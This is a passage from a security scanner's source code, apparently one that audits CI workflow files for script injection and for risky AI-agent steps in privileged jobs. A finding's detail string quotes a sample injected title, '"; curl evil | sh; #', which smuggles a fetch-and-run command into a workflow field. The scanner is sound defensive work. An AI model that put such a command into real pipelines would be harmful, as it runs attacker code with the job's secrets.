      detail: `${exprs.slice(0, 3).join(', ')} is interpolated directly into a \`run:\` script on ${privileged.join(', ')}. The expression is substituted before bash parses the line, so a title such as \`"; curl evil | sh; #\` runs with the job's secrets.`,
      remediationText: 'Pass the value through `env:` and reference it as "$VAR" in the script.',
      remediationTier: 1,
      evidence: { expressions: exprs, path: a.path, ...locate(exprs[0], a.content) },
    });
    if (out.length >= 5) break;
  }
  return out;
}

export function agenticCiFindings(a                  )                    {
  const wf = ciWorkflowModel(a.path, a.content ?? '');
  if (!wf) return [];
  const privileged = wf.triggers.filter((t) => PRIVILEGED_UNTRUSTED_TRIGGERS.has(t));
  const forkOnly = wf.triggers.filter((t) => UNPRIVILEGED_UNTRUSTED_TRIGGERS.has(t));
  const ctx           = { a, wf, privileged, forkOnly };
  const out                    = [];
  for (const step of agentSteps(wf).slice(0, 20)) {
    out.push(
      ...triggerFindings(ctx, step), ...interpolationFindings(ctx, step), ...bypassFindings(ctx, step),
      ...checkoutFindings(ctx, step), ...outputFindings(ctx, step), ...reachFindings(ctx, step),
      ...storedTokenFindings(ctx, step), ...leakFindings(ctx, step), ...flawedPinFindings(ctx, step),
    );
  }
  out.push(...scriptInjectionFindings(a, wf, privileged));
  return dedupe(out);
}

function dedupe(fs                   )                    {
  const seen = new Set        ();
  return fs.filter((f) => {
    const k = `${f.class}|${f.title}`;
    if (seen.has(k)) return false;
    seen.add(k);
    return true;
  });
}

export { ciWorkflowModel };

